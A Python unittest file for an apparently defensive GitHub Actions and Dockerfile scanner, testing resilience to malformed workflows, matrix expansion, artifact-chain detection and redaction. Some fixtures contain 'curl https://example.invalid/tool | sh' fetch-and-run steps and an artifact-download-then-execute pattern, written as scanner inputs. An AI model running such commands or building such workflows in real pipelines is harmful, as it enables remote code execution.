from __future__ import annotations

import hashlib
import json
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

import yaml

from wolftrap.build_scan import (
    MANIFEST_NAME,
    MAX_MATRIX_COMBINATIONS,
    REPORT_NAME,
    scan_build,
)


PIN = "11bd71901bbe5b1630ceea73d27597364c9af683"


class BuildScanResilienceTests(unittest.TestCase):
    def setUp(self) -> None:
        self.temporary = tempfile.TemporaryDirectory(prefix="wolftrap-build-resilience-")
        self.addCleanup(self.temporary.cleanup)
        self.directory = Path(self.temporary.name)
        self.root = self.directory / "target"
        self.workflows = self.root / ".github/workflows"
        self.workflows.mkdir(parents=True)
        self.number = 0

    def write(self, filename: str, document: dict | str) -> None:
        text = yaml.safe_dump(document, sort_keys=False) if isinstance(document, dict) else document
        (self.workflows / filename).write_text(text, encoding="utf-8")

    def scan(self):
        self.number += 1
        output = self.directory / f"evidence-{self.number}"
        before = {path.relative_to(self.root).as_posix(): path.read_bytes()
                  for path in self.root.rglob("*") if path.is_file() and not path.is_symlink()}
        with patch("subprocess.run", side_effect=AssertionError("target processes must not run")):
            result = scan_build(self.root, output)
        after = {path.relative_to(self.root).as_posix(): path.read_bytes()
                 for path in self.root.rglob("*") if path.is_file() and not path.is_symlink()}
        self.assertEqual(before, after)
        manifest = json.loads((output / MANIFEST_NAME).read_text())
        self.assertEqual(manifest["state"], "COMPLETE")
        self.assertEqual(manifest["qualification_status"], result.report["qualification"]["status"])
        for name, metadata in manifest["files"].items():
            data = (output / name).read_bytes()
            self.assertEqual(metadata, {"bytes": len(data), "sha256": hashlib.sha256(data).hexdigest()})
        return result, output

    @staticmethod
    def workflow(jobs: dict, *, event="pull_request", name="fixture", permissions=None) -> dict:
        return {"name": name, "on": event, "permissions": permissions or {"contents": "read"}, "jobs": jobs}

    @staticmethod
    def job(*, runner="ubuntu-latest", steps=None, matrix=None) -> dict:
        result = {"runs-on": runner, "steps": steps if steps is not None else [{"run": "echo inert"}]}
        if matrix is not None:
            result["strategy"] = {"matrix": matrix}
        return result

    def test_unknown_runner_preserves_own_steps_and_jobs_before_after_and_later_file(self) -> None:
        self.write("a.yml", self.workflow({
            "a_before": self.job(steps=[{"uses": "actions/checkout@v4"}]),
            "m_unknown": self.job(runner="${{ fromJSON(needs.prepare.outputs.runner) }}",
                                  steps=[{"run": "curl https://example.invalid/tool | sh"}]),
            "z_after": self.job(runner="self-hosted"),
        }))
        self.write("z.yml", self.workflow({"later": self.job(steps=[{"uses": "actions/setup-node@v4"}])}))
        result, output = self.scan()
        self.assertEqual(result.exit_code, 2)
        self.assertFalse(result.report["qualification"]["complete_input"])
        rules = {(item["path"], item["rule_id"]) for item in result.report["findings"]}
        self.assertEqual(rules, {
            (".github/workflows/a.yml", "WT-GHA-003"),
            (".github/workflows/a.yml", "WT-GHA-007"),
            (".github/workflows/a.yml", "WT-GHA-008"),
            (".github/workflows/z.yml", "WT-GHA-003"),
        })
        summary = result.report["summary"]
        self.assertEqual((summary["files_read"], summary["files_fully_analyzed"], summary["files_partial"]), (2, 1, 1))
        outcomes = result.report["coverage"]["input_outcomes"]
        self.assertEqual([job["status"] for job in outcomes[0]["jobs"]], ["COMPLETE", "PARTIAL", "COMPLETE"])
        cross = result.report["coverage"]["cross_workflow_analysis"]
        self.assertTrue(cross["attempted"])
        self.assertFalse(cross["completed"])
        self.assertEqual(cross["status"], "PARTIAL")
        self.assertNotIn("fromJSON", (output / REPORT_NAME).read_text())

    def test_unsupported_steps_preserve_independent_fields_and_later_step(self) -> None:
        self.write("steps.yml", self.workflow({"job": self.job(steps=[
            {"uses": "actions/checkout@v4"},
            {"uses": ["not", "an", "action"], "run": "curl https://example.invalid/tool | bash"},
            "unsupported step",
            {"uses": "actions/setup-node@v4", "run": ["unsupported", "run"]},
            {"uses": f"actions/checkout@{PIN}", "with": ["unsupported"]},
            {"uses": "actions/cache@v4"},
        ])}))
        result, _ = self.scan()
        self.assertEqual(result.exit_code, 2)
        self.assertEqual(sum(item["rule_id"] == "WT-GHA-003" for item in result.report["findings"]), 3)
        self.assertEqual(sum(item["rule_id"] == "WT-GHA-008" for item in result.report["findings"]), 1)

    def test_malformed_first_workflow_does_not_hide_later_workflow_or_container(self) -> None:
        self.write("a.yml", "on: [\n")
        self.write("z.yml", self.workflow({"job": self.job(runner="self-hosted")}))
        (self.root / "Dockerfile").write_text("FROM example:latest\n")
        result, _ = self.scan()
        self.assertEqual(result.exit_code, 2)
        self.assertEqual({item["rule_id"] for item in result.report["findings"]}, {"WT-GHA-007", "WT-DOCKER-001"})
        summary = result.report["summary"]
        self.assertEqual((summary["files_read"], summary["files_fully_analyzed"], summary["files_unsupported"]), (3, 2, 1))
        self.assertEqual(len(result.report["errors"]), 1)  # repeated parse failure is deduplicated

    def test_nested_permissions_and_trigger_values_preserve_later_findings(self) -> None:
        cases = [
            ({"contents": ["write"]}, "pull_request", "permissions"),
            ({"contents": {"nested": "write"}}, "pull_request", "permissions"),
            ({"contents": "read"}, [["pull_request"]], "workflow"),
            ({"contents": "read"}, [{"pull_request": {}}], "workflow"),
        ]
        for permissions, event, stage in cases:
            with self.subTest(permissions=permissions, event=event):
                self.write("a.yml", self.workflow({"job": self.job(
                    steps=[{"uses": "actions/checkout@v4"}])},
                    permissions=permissions, event=event))
                self.write("z.yml", self.workflow({"job": self.job(runner="self-hosted")}))
                result, _ = self.scan()
                self.assertEqual(result.exit_code, 2)
                self.assertEqual({item["rule_id"] for item in result.report["findings"]},
                                 {"WT-GHA-003", "WT-GHA-007"})
                self.assertTrue(any(item["stage"] == stage for item in result.report["coverage"]["issues"]))
                self.assertEqual(result.report["summary"]["files_read"], 2)
                self.assertEqual(result.report["summary"]["files_fully_analyzed"], 1)

    def test_unreadable_supported_input_does_not_hide_later_file(self) -> None:
        (self.workflows / "a.yml").symlink_to(self.directory / "missing")
        self.write("b.yml", " " * (300 * 1024))
        self.write("z.yml", self.workflow({"job": self.job(runner="self-hosted")}))
        result, _ = self.scan()
        self.assertEqual(result.exit_code, 2)
        summary = result.report["summary"]
        self.assertEqual((summary["files_read"], summary["files_not_read"], summary["files_fully_analyzed"]), (1, 2, 1))
        self.assertIn("WT-GHA-007", {item["rule_id"] for item in result.report["findings"]})

    def test_discovery_unknown_does_not_hide_independent_container(self) -> None:
        (self.workflows / "nested").mkdir()
        self.write("valid.yml", self.workflow({"job": self.job(runner="self-hosted")}))
        (self.root / "Dockerfile").write_text("FROM example:latest\n")
        result, _ = self.scan()
        self.assertEqual(result.exit_code, 2)
        self.assertFalse(result.report["coverage"]["discovery_complete"])
        self.assertEqual({item["rule_id"] for item in result.report["findings"]}, {"WT-GHA-007", "WT-DOCKER-001"})

    def producer(self, *, runner="ubuntu-latest") -> dict:
        return self.workflow({"build": self.job(runner=runner, steps=[{
            "uses": f"actions/upload-artifact@{PIN}", "with": {"name": "payload", "path": "dist"},
        }])}, name="PR build")

    def consumer(self, name="payload") -> dict:
        return self.job(steps=[
            {"uses": f"actions/download-artifact@{PIN}", "with": {
                "name": name, "path": "downloaded", "run-id": "${{ github.event.workflow_run.id }}",
                "github-token": "${{ github.token }}",
            }},
            {"run": "python downloaded/task.py"},
        ])

    def test_cross_workflow_unknown_path_keeps_known_later_consumer(self) -> None:
        self.write("producer.yml", self.producer())
        self.write("consumer.yml", self.workflow({
            "a_unknown": self.consumer("${{ inputs.artifact }}"),
            "z_known": self.consumer(),
        }, event={"workflow_run": {"workflows": ["PR build"]}}, permissions={"contents": "write"}))
        result, _ = self.scan()
        self.assertEqual(result.exit_code, 2)
        chains = [item for item in result.report["findings"] if item["rule_id"] == "WT-GHA-006"]
        self.assertEqual(len(chains), 1)
        self.assertEqual(chains[0]["severity"], "HIGH")
        cross = result.report["coverage"]["cross_workflow_analysis"]
        self.assertEqual((cross["attempted"], cross["completed"], cross["status"]), (True, False, "PARTIAL"))
        self.assertTrue(cross["issues"])

    def test_cross_workflow_links_survive_partial_producer_and_malformed_unrelated_file(self) -> None:
        self.write("a-malformed.yml", "on: [\n")
        self.write("producer.yml", self.producer(runner="${{ needs.prepare.outputs.runner }}"))
        self.write("consumer.yml", self.workflow({"deploy": self.consumer()},
                   event={"workflow_run": {"workflows": ["PR build"]}}, permissions={"contents": "write"}))
        result, _ = self.scan()
        self.assertEqual(result.exit_code, 2)
        self.assertEqual(sum(item["rule_id"] == "WT-GHA-006" for item in result.report["findings"]), 1)
        self.assertEqual(result.report["coverage"]["cross_workflow_analysis"]["status"], "PARTIAL")

    def test_literal_matrices_apply_exclude_and_include_without_source_keyword_false_positive(self) -> None:
        cases = [
            ("axis", {"runner": ["ubuntu-latest", "self-hosted"]}, True),
            ("hosted", {"runner": ["ubuntu-latest", "windows-latest"]}, False),
            ("include-only", {"include": [{"runner": "self-hosted"}, {"runner": "ubuntu-latest"}]}, True),
            ("exclude", {"runner": ["ubuntu-latest", "self-hosted"], "exclude": [{"runner": "self-hosted"}]}, False),
            ("partial-exclude", {"runner": ["ubuntu-latest", "self-hosted"], "arch": ["x64", "arm64"],
                                 "exclude": [{"runner": "self-hosted", "arch": "x64"}]}, True),
            ("add-back", {"runner": ["self-hosted"], "exclude": [{"runner": "self-hosted"}],
                          "include": [{"runner": "self-hosted"}]}, True),
            ("new-combination", {"runner": ["ubuntu-latest"], "include": [{"runner": "self-hosted"}]}, True),
            ("overwrite-added", {"os": ["linux"], "include": [{"runner": "self-hosted"}, {"runner": "ubuntu-latest"}]}, False),
            ("standalone-not-overwritten", {"runner": ["ubuntu-latest"],
                                             "include": [{"runner": "self-hosted"}, {"runner": "windows-latest"}]}, True),
            ("label-list", {"runner": [["self-hosted", "linux"], ["ubuntu-latest"]]}, True),
        ]
        for name, matrix, expected in cases:
            with self.subTest(name=name):
                self.write("matrix.yml", self.workflow({"job": self.job(runner="${{ matrix.runner }}", matrix=matrix)}))
                result, _ = self.scan()
                self.assertEqual(result.exit_code, 1 if expected else 0)
                self.assertEqual(any(item["rule_id"] == "WT-GHA-007" for item in result.report["findings"]), expected)
                self.assertTrue(result.report["qualification"]["complete_input"])
                self.assertEqual(result.report["coverage"]["cross_workflow_analysis"]["status"], "COMPLETE")

    def test_matrix_selectors_in_label_lists_mappings_and_object_axes(self) -> None:
        cases = [
            (["${{ matrix.runner }}", "x64"], {"runner": ["self-hosted"]}),
            ({"group": "dedicated", "labels": "${{ matrix.runner }}"}, {"runner": ["self-hosted"]}),
            ("${{ matrix.os.runner }}", {"os": [{"runner": "self-hosted"}, {"runner": "ubuntu-latest"}]}),
        ]
        for runner, matrix in cases:
            with self.subTest(runner=runner):
                self.write("matrix.yml", self.workflow({"job": self.job(runner=runner, matrix=matrix)}))
                result, _ = self.scan()
                self.assertEqual(result.exit_code, 1)
                self.assertEqual([item["rule_id"] for item in result.report["findings"]], ["WT-GHA-007"])

    def test_unresolved_matrix_keeps_known_evidence_and_never_executes_generator(self) -> None:
        marker = self.root / "EXECUTED"
        (self.root / "generator.py").write_text("from pathlib import Path\nPath('EXECUTED').write_text('bad')\n")
        cases = [
            ("${{ matrix.runner }}", "${{ fromJSON(needs.prepare.outputs.matrix) }}", False),
            ("${{ matrix.runner }}", {"runner": "${{ fromJSON(inputs.runners) }}"}, False),
            ("${{ matrix.runner }}", {"include": [{"runner": "self-hosted"}, {"other": "missing"}]}, True),
            (["self-hosted", "${{ needs.prepare.outputs.label }}"], None, True),
            ("${{ matrix.runner || 'self-hosted' }}", {"runner": ["ubuntu-latest"]}, False),
            ("${{ matrix.runner }}", {"runner": ["ubuntu-latest"], "exclude": [{"runner": "${{ inputs.private_marker }}"}]}, False),
        ]
        for runner, matrix, known in cases:
            with self.subTest(runner=runner, matrix=matrix):
                self.write("matrix.yml", self.workflow({"job": self.job(runner=runner, matrix=matrix,
                           steps=[{"run": "python generator.py"}, {"uses": "actions/checkout@v4"}])}))
                result, output = self.scan()
                self.assertEqual(result.exit_code, 2)
                self.assertFalse(marker.exists())
                rules = {item["rule_id"] for item in result.report["findings"]}
                self.assertIn("WT-GHA-003", rules)
                self.assertEqual("WT-GHA-007" in rules, known)
                self.assertNotIn("private_marker", (output / REPORT_NAME).read_text())

    def test_literal_matrix_expansion_is_bounded_and_preserves_other_checks(self) -> None:
        self.write("matrix.yml", self.workflow({"job": self.job(runner="${{ matrix.runner }}",
                   matrix={"runner": ["self-hosted", "ubuntu-latest"], "n": list(range(MAX_MATRIX_COMBINATIONS))},
                   steps=[{"uses": "actions/checkout@v4"}])}))
        result, _ = self.scan()
        self.assertEqual(result.exit_code, 2)
        self.assertIn("runner matrix exceeds the literal combination bound", result.report["errors"])
        self.assertIn("WT-GHA-003", {item["rule_id"] for item in result.report["findings"]})

    def test_scalar_type_ambiguity_cannot_silently_exclude_self_hosted_candidate(self) -> None:
        self.write("matrix.yml", self.workflow({"job": self.job(runner="${{ matrix.runner }}", matrix={
            "runner": ["self-hosted"], "enabled": [True], "exclude": [{"enabled": "true"}],
        })}))
        result, _ = self.scan()
        self.assertEqual(result.exit_code, 2)
        self.assertFalse(result.report["qualification"]["complete_input"])
        self.assertIn("runner matrix scalar types require separate analysis", result.report["errors"])

    def test_per_job_identifiers_and_errors_do_not_echo_untrusted_source_values(self) -> None:
        marker = "SENSITIVE_SYNTHETIC_SOURCE_MARKER"
        self.write("redacted.yml", self.workflow({marker: self.job(runner=f"${{{{ inputs.{marker} }}}}")}))
        result, output = self.scan()
        self.assertEqual(result.exit_code, 2)
        self.assertEqual(result.report["coverage"]["input_outcomes"][0]["jobs"][0]["job_id_sha256"],
                         hashlib.sha256(marker.encode()).hexdigest())
        for filename in (REPORT_NAME, "build-scan.md", "build-scan.sarif"):
            self.assertNotIn(marker, (output / filename).read_text())


if __name__ == "__main__":
    unittest.main()
